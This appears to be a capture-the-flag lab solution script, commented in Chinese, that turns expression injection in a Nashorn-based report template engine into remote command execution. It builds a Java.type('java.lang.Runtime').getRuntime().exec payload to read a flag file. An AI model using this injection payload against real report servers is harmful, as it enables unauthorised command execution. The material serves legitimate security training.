"""L2 · 从"读文件"升级到"执行命令"

Nashorn 里有一个全局对象 Java，它的 type() 方法能直接拿到任意 Java 类。
这与真实帆软表达式引擎能调用 Java 类是同一类问题：模板引擎的能力面
本来就很大，一旦参数可控，"表达式注入"和"代码执行"之间只差一行 payload。

这条 payload 做三件事：
  1. Java.type("java.lang.Runtime").getRuntime().exec("cat /flag_l2")
  2. 把进程的 stdout 包进 Scanner
  3. next() 读出第一行（FLAG 是单行，没有空格，正好一个 token）

跑法：python3 03_rce.py
"""

import sys

from _util import VULN, cell, find_flag, js_exec, report

CMD = "cat /flag_l2"


def main():
    print("L2 · 表达式引擎 RCE\n")
    payload = js_exec(CMD)
    print("  参数: %s\n" % payload)

    d = report(VULN, payload)
    value = cell(d.get("rendered", ""))
    print("  注入单元格的计算结果: %s\n" % value)

    flag = find_flag(value)
    if not flag:
        print("[-] 没拿到 flag。看 rendered 开头有没有 ERR: 判断是语法错还是权限问题。",
              file=sys.stderr)
        return 1

    print("[+] L2 flag: %s" % flag)
    print("\n要点：引擎能调 Java 类 = 参数可控处等价于任意命令执行。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
